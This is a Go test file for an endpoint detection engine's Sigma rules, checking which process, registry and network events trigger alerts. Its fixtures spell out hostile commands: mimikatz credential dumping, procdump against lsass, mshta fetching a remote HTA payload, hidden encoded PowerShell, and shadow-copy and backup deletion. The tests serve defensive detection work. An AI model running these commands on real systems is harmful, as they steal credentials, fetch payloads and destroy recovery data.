package detection

import (
	"context"
	"testing"

	pb "sentinel/pkg/common"
)

// The built-in rules are Go values whose list selectors are typed []string,
// while rules read from YAML produce []interface{}. Both shapes must be
// evaluated the same way, otherwise a shipped rule can never fire.
func TestSigma_BuiltinRulesMatch(t *testing.T) {
	tests := []struct {
		name      string
		event     *pb.Event
		agentOS   string
		wantRules []string
	}{
		{
			name: "credential dumping tool",
			event: processEvent("mimikatz.exe", `C:\Users\bob\AppData\Local\Temp\mimikatz.exe`,
				`mimikatz.exe sekurlsa::logonpasswords`, "cmd.exe"),
			agentOS:   "windows",
			wantRules: []string{"edr-007"},
		},
		{
			name: "plain interactive shell started by explorer is not flagged",
			event: processEvent("cmd.exe", `C:\Windows\System32\cmd.exe`, `cmd.exe /c dir`,
				`C:\Windows\explorer.exe`),
			agentOS:   "windows",
			wantRules: nil,
		},
		{
			name: "mshta proxy started by explorer",
			event: processEvent("mshta.exe", `C:\Windows\System32\mshta.exe`, `mshta.exe http://198.51.100.10/loader.hta`,
				`C:\Windows\explorer.exe`),
			agentOS: "windows",
			// Also matches edr-023 (ClickFix / remote payload launched from explorer).
			wantRules: []string{"edr-014", "edr-023"},
		},
		{
			name: "encoded PowerShell",
			event: processEvent("powershell.exe", `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
				"powershell.exe -nop -w hidden -enc SQBFAFgA", `C:\Windows\explorer.exe`),
			agentOS: "windows",
			// The obfuscated shell was started by explorer, which edr-014 also reports.
			wantRules: []string{"edr-001", "edr-014"},
		},
		{
			name: "shell without suspicious arguments",
			event: processEvent("powershell.exe", `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
				"powershell.exe Get-ChildItem", "services.exe"),
			agentOS:   "windows",
			wantRules: nil,
		},
	}

	engine := loadedBuiltinEngine(t)

	for _, tt := range tests {
		alerts, err := engine.EvaluateEvent(context.Background(), tt.event, tt.agentOS)
		if err != nil {
			t.Fatalf("%s: %v", tt.name, err)
		}
		if got := alertIDs(alerts); !equalStrings(got, tt.wantRules) {
			t.Errorf("%s: rules = %v, want %v", tt.name, got, tt.wantRules)
		}
		for _, alert := range alerts {
			if alert.Source != RuleSourceBuiltin || alert.Engine != SigmaEngineName || alert.EngineVersion == "" {
				t.Errorf("%s: alert %s does not say where it comes from: %+v", tt.name, alert.RuleID, alert)
			}
		}
	}
}

// Known credential-management tools must not trigger the credential-dumping
// rule even though their names contain "credential".
func TestSigma_CredentialDumpingExcludesKnownCredentialTools(t *testing.T) {
	engine := loadedBuiltinEngine(t)

	notTrusted := []struct {
		name  string
		event *pb.Event
	}{
		{
			name: "docker credential helper",
			event: processEvent("docker-credential-wincred.exe", `C:\Program Files\Docker\docker-credential-wincred.exe`,
				`docker-credential-wincred.exe list`, "explorer.exe"),
		},
		{
			name:  "wincred helper",
			event: processEvent("wincred.exe", `C:\Windows\System32\wincred.exe`, `wincred.exe`, "services.exe"),
		},
	}
	for _, tt := range notTrusted {
		alerts, err := engine.EvaluateEvent(context.Background(), tt.event, "windows")
		if err != nil {
			t.Fatalf("%s: %v", tt.name, err)
		}
		for _, alert := range alerts {
			if alert.RuleID == "edr-007" {
				t.Errorf("%s: credential dumping fired on a known benign tool: %v", tt.name, alertIDs(alerts))
			}
		}
	}

	// Real credential dumping tools must still be detected.
	event := processEvent("mimikatz.exe", `C:\Users\bob\AppData\Local\Temp\mimikatz.exe`,
		`mimikatz.exe sekurlsa::logonpasswords`, "explorer.exe")
	alerts, err := engine.EvaluateEvent(context.Background(), event, "windows")
	if err != nil {
		t.Fatal(err)
	}
	found := false
	for _, alert := range alerts {
		if alert.RuleID == "edr-007" {
			found = true
		}
	}
	if !found {
		t.Errorf("mimikatz.exe did not trigger edr-007: %v", alertIDs(alerts))
	}
}

func TestSigma_CredentialDumpingExcludesLegitLSASS(t *testing.T) {
	engine := loadedBuiltinEngine(t)

	legit := processEvent("lsass.exe", `C:\Windows\System32\lsass.exe`, "", `C:\Windows\System32\wininit.exe`)
	alerts, err := engine.EvaluateEvent(context.Background(), legit, "windows")
	if err != nil {
		t.Fatal(err)
	}
	for _, alert := range alerts {
		if alert.RuleID == "edr-007" {
			t.Errorf("legitimate lsass.exe triggered edr-007: %v", alertIDs(alerts))
		}
	}

	suspicious := []struct {
		name  string
		event *pb.Event
	}{
		{
			name:  "masqueraded lsass outside System32",
			event: processEvent("lsass.exe", `C:\Temp\lsass.exe`, "", `C:\Windows\explorer.exe`),
		},
		{
			name:  "procdump targeting lsass",
			event: processEvent("procdump.exe", `C:\Tools\procdump.exe`, `procdump.exe -ma lsass.exe C:\Temp\lsass.dmp`, `C:\Windows\System32\cmd.exe`),
		},
		{
			name:  "System32 lsass with non-wininit parent",
			event: processEvent("lsass.exe", `C:\Windows\System32\lsass.exe`, "", `C:\Windows\System32\cmd.exe`),
		},
	}
	for _, tt := range suspicious {
		alerts, err := engine.EvaluateEvent(context.Background(), tt.event, "windows")
		if err != nil {
			t.Fatalf("%s: %v", tt.name, err)
		}
		found := false
		for _, alert := range alerts {
			if alert.RuleID == "edr-007" {
				found = true
			}
		}
		if !found {
			t.Errorf("%s did not trigger edr-007: %v", tt.name, alertIDs(alerts))
		}
	}
}

// Common Node.js usage must not trigger the NodeJS JavaScript-execution rule.
func TestSigma_NodeJSExcludesKnownUsage(t *testing.T) {
	rule := parseRule(t, `
title: NodeJS Execution of JavaScript File
id: test-nodejs-filter
level: low
logsource:
    category: process_creation
    product: windows
detection:
    selection_img:
        - Image|endswith: '\node.exe'
        - OriginalFileName: 'node.exe'
        - Product: 'Node.js'
    selection_cmd:
        CommandLine|contains: '.js'
    filter_known_nodejs:
        CommandLine|contains:
            - '\node_modules\'
            - '\npm\'
            - '\npx\'
            - 'package.json'
            - 'node.exe -e'
            - 'npm '
            - 'npx '
    condition: all of selection_* and not filter_known_nodejs
`)
	engine := engineWith(t, rule)

	benign := []struct {
		name  string
		event *pb.Event
	}{
		{
			name: "node_modules script",
			event: processEvent("node.exe", `C:\Program Files\nodejs\node.exe`,
				`node C:\app\node_modules\webpack\bin\webpack.js`, "explorer.exe"),
		},
		{
			name: "npm install",
			event: processEvent("node.exe", `C:\Program Files\nodejs\node.exe`,
				`C:\Program Files\nodejs\node.exe npm install`, "explorer.exe"),
		},
	}
	for _, tt := range benign {
		alerts, _ := engine.EvaluateEvent(context.Background(), tt.event, "windows")
		if len(alerts) != 0 {
			t.Errorf("%s: rule fired on benign node.js usage: %v", tt.name, alertIDs(alerts))
		}
	}

	// Suspicious node.js invocation outside known paths must still alert.
	alerts, _ := engine.EvaluateEvent(context.Background(), processEvent("node.exe", `C:\Temp\malicious\node.exe`,
		`node C:\Temp\payload.js`, "explorer.exe"), "windows")
	if len(alerts) == 0 {
		t.Errorf("suspicious node.js usage did not trigger the rule")
	}
}

func TestSigma_BuiltinRulesIgnoreOtherLogSources(t *testing.T) {
	engine := loadedBuiltinEngine(t)

	// edr-009 (scheduled_task) lists "*update*" but its log source is not
	// process creation: it must not fire on a process event.
	event := processEvent("update.exe", `C:\Temp\update.exe`, `update.exe /silent`, "cmd.exe")
	alerts, err := engine.EvaluateEvent(context.Background(), event, "windows")
	if err != nil {
		t.Fatal(err)
	}
	for _, alert := range alerts {
		if alert.RuleID == "edr-009" || alert.RuleID == "edr-006" || alert.RuleID == "edr-015" {
			t.Errorf("rule %s fired on a process event although its log source is not process creation", alert.RuleID)
		}
	}
}

func TestSigma_InvalidHashIsNotOfferedToRules(t *testing.T) {
	engine := engineWith(t, parseRule(t, `
title: Known tool by hash
id: test-sha256
level: high
logsource:
    category: process_creation
detection:
    selection:
        sha256: 'd41d8cd98f00b204e9800998ecf8427e'
    condition: selection
`))

	// The value is an MD5 digest placed where a SHA-256 is expected.
	event := processEvent("x.exe", `C:\Temp\x.exe`, "x.exe", "")
	event.GetProcess().Hash = "D41D8CD98F00B204E9800998ECF8427E"
	alerts, err := engine.EvaluateEvent(context.Background(), event, "windows")
	if err != nil {
		t.Fatal(err)
	}
	if len(alerts) != 0 {
		t.Fatalf("a value that is not a SHA-256 matched a SHA-256 rule: %v", alertIDs(alerts))
	}

	const digest = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
	engine = engineWith(t, parseRule(t, `
title: Known tool by hash
id: test-sha256-valid
level: high
logsource:
    category: process_creation
detection:
    selection:
        Hashes|contains: 'SHA256=`+digest+`'
    condition: selection
`))
	event.GetProcess().Hash = "  " + upper(digest) + " "
	alerts, err = engine.EvaluateEvent(context.Background(), event, "windows")
	if err != nil || len(alerts) != 1 {
		t.Fatalf("a valid SHA-256 in upper case did not match: alerts=%v err=%v", alertIDs(alerts), err)
	}
}

// The IPv4-mapped spelling of an address is the same address for a rule.
func TestSigma_AddressesAreComparedInCanonicalForm(t *testing.T) {
	engine := engineWith(t, parseRule(t, `
title: Connection to a known address
id: test-destination
level: medium
logsource:
    category: network_connection
detection:
    selection:
        DestinationIp: '203.0.113.7'
        DestinationPort: 4444
    condition: selection
`))

	event := networkEvent("powershell.exe", "::ffff:203.0.113.7", 4444)
	alerts, err := engine.EvaluateEvent(context.Background(), event, "windows")
	if err != nil || len(alerts) != 1 {
		t.Fatalf("alerts=%v err=%v", alertIDs(alerts), err)
	}

	// An address that is not one is not rewritten into anything.
	event = networkEvent("powershell.exe", "not-an-ip", 4444)
	if alerts, err = engine.EvaluateEvent(context.Background(), event, "windows"); err != nil || len(alerts) != 0 {
		t.Fatalf("alerts=%v err=%v", alertIDs(alerts), err)
	}
}

func TestSigma_NonFileHashEnvelopesIgnoredByFileRules(t *testing.T) {
	engine := loadedBuiltinEngine(t)
	ctx := context.Background()

	// Regression: Chrome browser-history Google search URL containing "model"
	// (*del* substring) transported over EVENT_TYPE_HASH must produce 0 alerts.
	googleURL := "https://www.google.com/search?q=ollama+error+llama_init_from_model"
	urlPayload, err := pb.EncodeURLPayload(pb.URLTelemetryPayload{
		URL:         googleURL,
		Domain:      "www.google.com",
		ProcessName: "chrome.exe",
		Source:      "browser_history",
		Timestamp:   1796907323,
	})
	if err != nil {
		t.Fatalf("EncodeURLPayload: %v", err)
	}
	urlEvent := &pb.Event{
		EventId:   "url-regression-1",
		HostId:    "casa-8ad633391e19",
		EventType: pb.EventType_EVENT_TYPE_HASH,
		Timestamp: 1796907323,
		EventData: &pb.Event_Hash{Hash: &pb.HashEvent{
			FilePath:    googleURL,
			ProcessName: urlPayload,
			Timestamp:   1796907323,
		}},
	}
	alerts, err := engine.EvaluateEvent(ctx, urlEvent, "windows")
	if err != nil {
		t.Fatalf("EvaluateEvent(url): %v", err)
	}
	if len(alerts) != 0 {
		t.Fatalf("expected 0 alerts for benign browser_history url event, got %v", alertIDs(alerts))
	}

	// All synthetic EVENT_TYPE_HASH envelopes must be ignored by file_* rules
	// even if FilePath ends with ".locked" (which matches edr-006 on real files).
	syntheticPrefixes := []string{
		pb.URLEventPrefix + `{"url":"https://example.com/doc.locked"}`,
		pb.EmailEventPrefix + `{"subject":"doc.locked"}`,
		pb.BehaviorEventPrefix + `{"kind":"entropy_burst"}`,
		"fim:modified|high|abc123",
		"yara:TestRule|high|TestThreat",
		"reg:set|high|details",
	}
	for _, proc := range syntheticPrefixes {
		ev := &pb.Event{
			EventId:   "synth-" + proc[:4],
			HostId:    "host-1",
			EventType: pb.EventType_EVENT_TYPE_HASH,
			EventData: &pb.Event_Hash{Hash: &pb.HashEvent{
				FilePath:    `C:\Users\bob\doc.locked`,
				ProcessName: proc,
			}},
		}
		got, err := engine.EvaluateEvent(ctx, ev, "windows")
		if err != nil {
			t.Fatalf("EvaluateEvent(%q): %v", proc, err)
		}
		for _, a := range got {
			if a.RuleID == "edr-006" || a.RuleID == "edr-015" {
				t.Errorf("synthetic envelope %q triggered file rule %s", proc, a.RuleID)
			}
		}
	}

	// Category-less Sigma rule referencing TargetFilename must also ignore url: envelopes.
	noCatEngine := engineWith(t, parseRule(t, `
title: Category-less file check
id: test-nocat-file
level: high
detection:
    selection:
        TargetFilename|contains: 'google.com'
    condition: selection
`))
	got, err := noCatEngine.EvaluateEvent(ctx, urlEvent, "windows")
	if err != nil {
		t.Fatalf("EvaluateEvent(noCat): %v", err)
	}
	if len(got) != 0 {
		t.Fatalf("expected 0 alerts for category-less rule on url: envelope, got %v", alertIDs(got))
	}

	// Genuine file hash event (no synthetic prefix) must still trigger edr-006.
	realFileEv := &pb.Event{
		EventId:   "real-file-1",
		HostId:    "host-1",
		EventType: pb.EventType_EVENT_TYPE_HASH,
		EventData: &pb.Event_Hash{Hash: &pb.HashEvent{
			FilePath:    `C:\Users\bob\doc.locked`,
			ProcessName: "ransom.exe",
		}},
	}
	got, err = engine.EvaluateEvent(ctx, realFileEv, "windows")
	if err != nil {
		t.Fatalf("EvaluateEvent(realFile): %v", err)
	}
	if !equalStrings(alertIDs(got), []string{"edr-006"}) {
		t.Fatalf("expected [edr-006] for real .locked file event, got %v", alertIDs(got))
	}

	// Genuine reg: event must still trigger edr-017.
	regEv := &pb.Event{
		EventId:   "real-reg-1",
		HostId:    "host-1",
		EventType: pb.EventType_EVENT_TYPE_HASH,
		EventData: &pb.Event_Hash{Hash: &pb.HashEvent{
			FilePath:    `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Evil`,
			ProcessName: `reg:set|high|C:\Temp\evil.exe`,
		}},
	}
	got, err = engine.EvaluateEvent(ctx, regEv, "windows")
	if err != nil {
		t.Fatalf("EvaluateEvent(reg): %v", err)
	}
	if !equalStrings(alertIDs(got), []string{"edr-017"}) {
		t.Fatalf("expected [edr-017] for reg event, got %v", alertIDs(got))
	}
}

func TestSigma_EDR015DestructiveTools(t *testing.T) {
	engine := loadedBuiltinEngine(t)
	ctx := context.Background()

	// Negative: real file hash events with "del" or "rm" substrings must not trigger edr-015.
	for _, path := range []string{
		`C:\Users\Admin\Downloads\llama-model.gguf`,
		`C:\Users\Admin\Downloads\firmware.bin`,
	} {
		ev := &pb.Event{
			EventId:   "file-benign",
			HostId:    "host-1",
			EventType: pb.EventType_EVENT_TYPE_HASH,
			EventData: &pb.Event_Hash{Hash: &pb.HashEvent{
				FilePath:    path,
				ProcessName: "chrome.exe",
			}},
		}
		alerts, err := engine.EvaluateEvent(ctx, ev, "windows")
		if err != nil {
			t.Fatalf("EvaluateEvent(%s): %v", path, err)
		}
		for _, a := range alerts {
			if a.RuleID == "edr-015" {
				t.Errorf("benign file %s triggered edr-015", path)
			}
		}
	}

	// Negative: benign administrative invocations.
	benignProcs := []struct {
		name string
		path string
		cmd  string
	}{
		{"vssadmin.exe", `C:\Windows\System32\vssadmin.exe`, `vssadmin.exe list shadows`},
		{"wbadmin.exe", `C:\Windows\System32\wbadmin.exe`, `wbadmin.exe get versions`},
		{"cipher.exe", `C:\Windows\System32\cipher.exe`, `cipher.exe /c C:\Users\bob\doc.txt`},
		{"bcdedit.exe", `C:\Windows\System32\bcdedit.exe`, `bcdedit.exe /enum`},
		{"cmd.exe", `C:\Windows\System32\cmd.exe`, `cmd.exe /c dir`},
	}
	for _, p := range benignProcs {
		ev := processEvent(p.name, p.path, p.cmd, "services.exe")
		alerts, err := engine.EvaluateEvent(ctx, ev, "windows")
		if err != nil {
			t.Fatalf("EvaluateEvent(%s): %v", p.cmd, err)
		}
		for _, a := range alerts {
			if a.RuleID == "edr-015" {
				t.Errorf("benign command %q triggered edr-015", p.cmd)
			}
		}
	}

	// Positive: destructive deletion / recovery inhibition commands must trigger edr-015.
	maliciousProcs := []struct {
		name string
		path string
		cmd  string
	}{
		{"vssadmin.exe", `C:\Windows\System32\vssadmin.exe`, `vssadmin.exe delete shadows /all /quiet`},
		{"wbadmin.exe", `C:\Windows\System32\wbadmin.exe`, `wbadmin.exe delete catalog -quiet`},
		{"wmic.exe", `C:\Windows\System32\wbem\wmic.exe`, `wmic.exe shadowcopy delete`},
		{"cipher.exe", `C:\Windows\System32\cipher.exe`, `cipher.exe /w:C:\`},
		{"sdelete64.exe", `C:\Tools\sdelete64.exe`, `sdelete64.exe -p 3 C:\secret.docx`},
		{"bcdedit.exe", `C:\Windows\System32\bcdedit.exe`, `bcdedit.exe /set {default} recoveryenabled no`},
	}
	for _, p := range maliciousProcs {
		ev := processEvent(p.name, p.path, p.cmd, "cmd.exe")
		alerts, err := engine.EvaluateEvent(ctx, ev, "windows")
		if err != nil {
			t.Fatalf("EvaluateEvent(%s): %v", p.cmd, err)
		}
		found := false
		for _, a := range alerts {
			if a.RuleID == "edr-015" {
				found = true
			}
		}
		if !found {
			t.Errorf("destructive command %q did not trigger edr-015 (got %v)", p.cmd, alertIDs(alerts))
		}
	}
}

func upper(s string) string {
	out := []byte(s)
	for i, c := range out {
		if c >= 'a' && c <= 'f' {
			out[i] = c - 'a' + 'A'
		}
	}
	return string(out)
}

// loadedBuiltinEngine loads the engine the way the server does, with an
// empty rules directory so only the built-in rules are present.
func loadedBuiltinEngine(t *testing.T) *DetectionEngine {
	t.Helper()
	t.Setenv("SIGMA_RULES_PATH", t.TempDir())
	engine := NewDetectionEngine()
	if err := engine.LoadSigmaRules(); err != nil {
		t.Fatal(err)
	}
	return engine
}

func equalStrings(a, b []string) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}
